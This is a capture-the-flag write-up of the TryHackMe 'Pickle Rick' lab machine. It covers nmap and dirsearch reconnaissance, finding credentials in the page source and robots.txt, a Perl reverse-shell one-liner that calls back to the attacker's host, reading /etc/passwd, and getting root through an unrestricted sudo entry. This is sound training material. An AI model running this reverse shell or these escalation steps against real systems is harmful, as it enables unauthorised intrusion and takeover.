---
date: 2025-03-01T00:49:05+08:00
title : 'TryHackMe-Pickle Rick v2'
categories:
  - Target Machine
tags:
  - tryhackme
---

```text
$ nmap -sVC -O 10.10.21.250 -p 22,80 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-02-28 11:51 EST
Nmap scan report for 10.10.21.250
Host is up (0.52s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 fe:d1:d9:94:b0:55:e3:55:48:ae:46:0c:35:a4:72:0a (RSA)
|   256 51:26:17:b8:ff:a9:96:7f:fe:8b:66:10:90:6a:d4:fd (ECDSA)
|_  256 4c:d2:07:b4:41:c3:b6:ed:70:61:87:2b:58:f0:b8:0f (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Rick is sup4r cool
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X
OS CPE: cpe:/o:linux:linux_kernel:4.15
OS details: Linux 4.15
Network Distance: 4 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

![截图 1](assets/001.png)

![截图 2](assets/002.png)

```text
Username: R1ckRul3s

$ dirsearch -u http://10.10.21.250 -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
Target: http://10.10.21.250/

[11:56:33] Starting:
[11:57:06] 301 -  313B  - /assets  ->  http://10.10.21.250/assets/
[11:58:13] 200 -   17B  - /robots.txt
[11:58:17] 403 -  277B  - /server-status


$ curl http://10.10.21.250/robots.txt
Wubbalubbadubdub
```

![截图 3](assets/003.png)

```text
R1ckRul3s:Wubbalubbadubdub
```

用这个凭证可以登录

![截图 4](assets/004.png)

```text
perl -e 'use Socket;$i="10.4.0.38";$p=1234;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [10.4.0.38] from (UNKNOWN) [10.10.21.250] 55320
/bin/sh: 0: can't access tty; job control turned off
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@ip-10-10-21-250:/var/www/html$ cat Sup3rS3cretPickl3Ingred.txt
mr. meeseek hair

www-data@ip-10-10-21-250:/var/www/html$ cat clue.txt
Look around the file system for the other ingredient.

www-data@ip-10-10-21-250:/var/www/html$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-timesync:x:100:102:systemd Time Synchronization,,,:/run/systemd:/bin/false
systemd-network:x:101:103:systemd Network Management,,,:/run/systemd/netif:/bin/false
systemd-resolve:x:102:104:systemd Resolver,,,:/run/systemd/resolve:/bin/false
syslog:x:104:108::/home/syslog:/bin/false
_apt:x:105:65534::/nonexistent:/bin/false
lxd:x:106:65534::/var/lib/lxd/:/bin/false
messagebus:x:107:111::/var/run/dbus:/bin/false
uuidd:x:108:112::/run/uuidd:/bin/false
dnsmasq:x:109:65534:dnsmasq,,,:/var/lib/misc:/bin/false
sshd:x:110:65534::/var/run/sshd:/usr/sbin/nologin
pollinate:x:111:1::/var/cache/pollinate:/bin/false
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
landscape:x:103:105::/var/lib/landscape:/usr/sbin/nologin
tss:x:112:119:TPM software stack,,,:/var/lib/tpm:/bin/false
tcpdump:x:113:120::/nonexistent:/usr/sbin/nologin
fwupd-refresh:x:114:121:fwupd-refresh user,,,:/run/systemd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin

www-data@ip-10-10-21-250:/var/www/html$ sudo -l
Matching Defaults entries for www-data on ip-10-10-21-250:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on ip-10-10-21-250:
    (ALL) NOPASSWD: ALL
www-data@ip-10-10-21-250:/var/www/html$ sudo su
root@ip-10-10-21-250:/var/www/html# id
uid=0(root) gid=0(root) groups=0(root)

root@ip-10-10-21-250:/home/rick# cat 'second ingredients'
1 jerry tear

root@ip-10-10-21-250:~# cat 3rd.txt
3rd ingredients: fleeb juice
```
